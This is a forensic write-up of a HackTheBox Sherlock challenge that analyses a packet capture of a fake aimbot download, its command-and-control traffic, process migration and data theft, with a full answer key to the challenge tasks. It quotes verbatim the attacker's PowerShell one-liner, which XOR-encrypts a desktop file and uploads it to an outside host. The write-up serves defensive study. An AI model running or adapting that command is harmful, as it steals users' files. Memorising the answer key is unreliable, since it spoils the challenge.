---
title: "HackTheBox — CincoDeTiburon (Sherlock)"
machine: "CincoDeTiburon"
image: /machines/cincodetiburon.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Easy"
os: "Windows"
date: "2026-12-21"
tags: ["sherlock", "dfir", "windows", "pcap", "wireshark", "process-attribution", "xor", "malware", "exfiltration"]
summary: "A Very Easy active Sherlock: a Windows PCAPNG with per-process capture metadata reconstructs a malformed-aimbot download, command-and-control, process migration into explorer.exe, and a PowerShell XOR-encrypted upload of SECRET.txt."
---

## Overview

**CincoDeTiburon** is a Very Easy **DFIR** Sherlock built around a single Windows packet capture. The story: a parent installed “Wireshark 5.0” on her son Blue’s PC and captured traffic while he downloaded and ran an aimbot.

The capture is unusually friendly to a responder: it is a **PCAPNG** with per-process metadata. Each packet is tagged with a Windows **Process ID**, and custom **process information blocks** provide the executable name, image path, command line, parent PID, user and start time. That lets us attribute every suspicious TCP flow to the process that owned it — and detect the moment the malicious process migrated into `explorer.exe`.

```text
Blue (10.0.0.34)
  │
  ├─ Firefox DNS + HTTP @ 02:02:37–39
  │    www.w3ch43t3rz.com:1234 → GET /download/RobRunAimBot.exe
  │
  ├─ PID 11164  RobRunAimBot.exe  (parent firefox.exe:8368)
  │    start 2026-12-07 02:02:40.739 UTC
  │    TCP → 10.0.0.6:9876  (C2)
  │
  ├─ PID 4680   explorer.exe      (attacker migrated here)
  │    TCP → 10.0.0.6:9876  (same C2, local port 50515)
  │
  └─ PID 4860   powershell.exe   (parent PID 7868)
       start 2026-12-07 02:07:02.395 UTC
       POST http://209.94.62.96:4321/stash
       XOR key H3sN0tC0mingH0m3 → C:\Users\Blue\Desktop\SECRET.txt
```

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | Site the victim downloaded the malicious file from | `www.w3ch43t3rz.com` |
| 2 | Name of the malicious file | `RobRunAimBot.exe` |
| 3 | IP the malicious file connected to | `10.0.0.6` |
| 4 | PID of the malicious process | `11164` |
| 5 | Start of the malicious process (UTC, second precision) | `2026-12-07 02:02:40` |
| 6 | Parent process and PPID of the malicious process | `firefox.exe:8368` |
| 7 | Process name and PID the attacker migrated to | `explorer.exe:4680` |
| 8 | Exfiltration IP and port | `209.94.62.96:4321` |
| 9 | Full path of the exfiltrated file | `C:\Users\Blue\Desktop\SECRET.txt` |
| 10 | XOR key used before exfiltration | `H3sN0tC0mingH0m3` |
| 11 | Secret in the exfiltrated document | `MomStillThinksImGood123` |

## Artifact and preparation

The Sherlock archive is `CincoDeTiburon.zip` (password `hacktheblue`). The verification hashes from this run:

```text
46e11bd561b96bc576bc1e5187ee6a965c4c7e8882bba0331741ed9dc0c077a9  CincoDeTiburon.zip
471ea1db67da742457fa2f8fa5d50290bf5f3b927041033e270073d5eaf814c3  CincoDeTiburon.pcapng
e431626d91572cc0a40c03c5e0031f153c95717ce5bb373bc77335947b986df4  RobRunAimBot.exe
```

Extract the capture:

```bash
mkdir cinco && cd cinco
7z x -p'hacktheblue' ../CincoDeTiburon.zip
file CincoDeTiburon.pcapng
# pcapng capture file - version 1.0
```

The capture file starts with Dumpcap/Wireshark 5.0 metadata from a Windows 10 22H2 host:

```text
Dumpcap (Wireshark) 5.0.0 (v5.0.0-0-gf4f95f36ce2f)
64-bit Windows 10 (22H2), build 19045
\Device\NPF_{331FD8EB-347D-4113-9068-A8A8EF1269E5}
Intel(R) PRO/1000 MT Desktop Adapter
```

## 1. Parsing the PCAPNG process metadata

Standard display filters in a current Wireshark expose the process ID on each frame; because this environment had no `tshark`, the PCAPNG was parsed directly in Python with `dpkt`/`struct`. Two custom pieces are important:

- **Process Information block** (`block type 2989`, signature `0x7f6e`): carries PID in the header and TLV options:
  - code `2` — process name
  - code `3` — image path
  - code `4` — command line
  - code `5` — parent PID
  - code `7` — user
  - code `9` — 64-bit start time in **Unix nanoseconds** (not Windows FILETIME)
- **Enhanced Packet Block option `8`**: 8-byte little-endian PID of the process that generated that packet.

Minimal parser for the process blocks:

```python
import struct, datetime

def parse_process_blocks(path):
    procs = {}
    with open(path, 'rb') as f:
        while True:
            h = f.read(8)
            if len(h) < 8:
                break
            bt, bl = struct.unpack('<II', h)
            body = f.read(bl - 8)
            if bt != 2989:
                continue
            sig, ver, plen, pid = struct.unpack('<IIII', body[:16])
            off = 16
            p = {'pid': pid}
            while off + 4 <= len(body):
                code, ln = struct.unpack('<HH', body[off:off+4])
                off += 4
                if code == 0:
                    break
                val = body[off:off+ln]
                off += (ln + 3) & ~3
                if code in (2, 3, 4, 7):
                    p[{2: 'name', 3: 'path', 4: 'cmdline', 7: 'user'}[code]] = val.rstrip(b'\0').decode('utf-8', 'replace')
                elif code == 5:
                    p['ppid'] = struct.unpack('<I', val[:4])[0]
                elif code == 9:
                    ns = struct.unpack('<Q', val[:8])[0]
                    p['start'] = datetime.datetime.fromtimestamp(ns / 1e9, datetime.timezone.utc)
            procs[pid] = p
    return procs
```

The key process records recoverable from the file are:

| PID | Process | PPID | Start (UTC) |
|---:|---|---:|---|
| 8368 | `firefox.exe` | 8348 | 2026-12-07 01:39:34.953754 |
| 12236 | `smartscreen.exe` | 816 | 2026-12-07 02:02:37.806409 |
| **11164** | **`RobRunAimBot.exe`** | **8368** | **2026-12-07 02:02:40.739164** |
| 4680 | `explorer.exe` | 4612 | 2026-12-07 01:39:17.700711 |
| 4860 | `powershell.exe` | 7868 | 2026-12-07 02:07:02.395539 |

`RobRunAimBot.exe` therefore starts at **02:02:40 UTC** with parent **`firefox.exe` PID 8368**.

- **Task 4 — malicious PID:** `11164`
- **Task 5 — malicious process start (UTC):** `2026-12-07 02:02:40`
- **Task 6 — parent process:PPID:** `firefox.exe:8368`

## 2. Malicious download — DNS and HTTP (Tasks 1–2)

The first suspicious lookup in the DNS stream is:

```text
2026-12-07 02:02:37.274  www.w3ch43t3rz.com
```

It resolves to `209.94.62.96`. Two seconds later Firefox opens TCP `10.0.0.34:50395 → 209.94.62.96:1234` and sends:

```http
GET /download/RobRunAimBot.exe HTTP/1.1
Host: www.w3ch43t3rz.com:1234
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:161.0) Gecko/20100101 Firefox/161.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Referer: http://www.w3ch43t3rz.com:1234/
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

The server is `Werkzeug/3.1.3 Python/3.13.5` and responds with an attachment:

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.3 Python/3.13.5
Date: Mon, 07 Dec 2026 02:02:29 GMT
Content-Disposition: attachment; filename=RobRunAimBot.exe
Content-Type: application/x-msdos-program
Content-Length: 7680
Last-Modified: Sun, 06 Dec 2026 21:38:16 GMT
```

Extracting the HTTP response body gives the 7,680-byte PE32 GUI executable `RobRunAimBot.exe`. `strings` shows a Firefox user-agent, the C2 IP `10.0.0.6`, and an encrypted `PAYLOAD:` blob.

- **Task 1 — download site:** `www.w3ch43t3rz.com`
- **Task 2 — malicious file:** `RobRunAimBot.exe`

## 3. Command-and-control and process migration (Tasks 3 and 7)

About 12 seconds after process start, PID `11164` opens a connection to the attacker C2.

```text
10.0.0.34:50402 → 10.0.0.6:9876   (PKT PID 11164, RobRunAimBot.exe)
10.0.0.34:50403 → 10.0.0.6:9876   (PKT PID 11164, RobRunAimBot.exe)
```

Both flows belong to PID **11164**. At **02:06:19.688**, a new connection to the same C2 appears:

```text
10.0.0.34:50515 ↔ 10.0.0.6:9876
```

Inspecting the PCAPNG per-packet option `8` (Process ID) on that flow shows **PID 4680**, which the process-information block resolves to **`explorer.exe`** (PPID `4612`). The C2 server does not change; the malicious session has simply migrated out of `RobRunAimBot.exe` into Explorer.

- **Task 3 — malicious file's C2 IP:** `10.0.0.6`
- **Task 7 — migrated process:name:pid:** `explorer.exe:4680`

## 4. PowerShell exfiltration and XOR decryption (Tasks 8–11)

At `02:07:02.395 UTC`, PID `4860` (`powershell.exe`, PPID `7868`) creates an HTTP connection to `209.94.62.96:4321`. Its process command line — stored verbatim in the PCAPNG process block — is:

```powershell
powershell -Command $k=[Text.Encoding]::ASCII.GetBytes('H3sN0tC0mingH0m3'); $d=[IO.File]::ReadAllBytes('C:\Users\Blue\Desktop\SECRET.txt'); for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor $k[$i % $k.Length]}; (New-Object Net.WebClient).UploadData('http://209.94.62.96:4321/stash','POST',$d)
```

The HTTP request is:

```http
POST /stash HTTP/1.1
Host: 209.94.62.96:4321
Content-Length: 851
Expect: 100-continue
Connection: Keep-Alive
```

The body is 851 bytes of XOR-encrypted data. Recover it from the TCP stream and decrypt with the repeating key from the command line:

```python
from pathlib import Path

raw = Path('stream_10.0.0.34_50526_209.94.62.96_4321.bin').read_bytes()
body = raw.split(b'\r\n\r\n', 1)[1]
key = b'H3sN0tC0mingH0m3'
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(body))
print(plain.decode())
```

The decrypted bytes are a personal journal (`11/23/2026`) complaining about cheating in a game, and containing the secret line:

```text
Anyway, the installer password is 'MomStillThinksImGood123'  better write it down because I forgot the last one again.
```

- **Task 8 — exfiltration endpoint:** `209.94.62.96:4321`
- **Task 9 — exfiltrated file path:** `C:\Users\Blue\Desktop\SECRET.txt`
- **Task 10 — encryption key:** `H3sN0tC0mingH0m3`
- **Task 11 — secret in the document:** `MomStillThinksImGood123`

## Defensive takeaways

- **Capture process attribution at the source.** The PCAPNG process blocks and per-packet PID metadata turned a noisy capture into an immediate process-level timeline; without them, attributing `10.0.0.6:9876` to `explorer.exe` would have required host telemetry.
- **Treat game-cheat downloads as untrusted executables.** `RobRunAimBot.exe` arrived over a newly registered-looking domain on a nonstandard port (`www.w3ch43t3rz.com:1234`) and immediately opened a long-lived connection to a second infrastructure host.
- **Watch for process migration.** A new outbound connection to the same C2 from `explorer.exe` is a high-signal detection, not normal browser traffic.
- **PowerShell command lines are encrypted-file-exfiltration evidence.** The full key, source path, loop and upload endpoint were all visible in the process command line; logging command-line creation is enough to reconstruct the output.
- **Containment:** block `209.94.62.96` and `10.0.0.6`, remove the downloaded executable and any persistence, rotate the installer password and any secret stored in `C:\Users\Blue\Desktop\SECRET.txt`, and review the Windows host for additional tasks or injected processes.

## References

- HackTheBox Sherlock — CincoDeTiburon: <https://app.hackthebox.com/sherlocks/CincoDeTiburon>
- MITRE ATT&CK — T1129 Shared Modules / T1055 Process Injection / T1041 Exfiltration Over C2 Channel
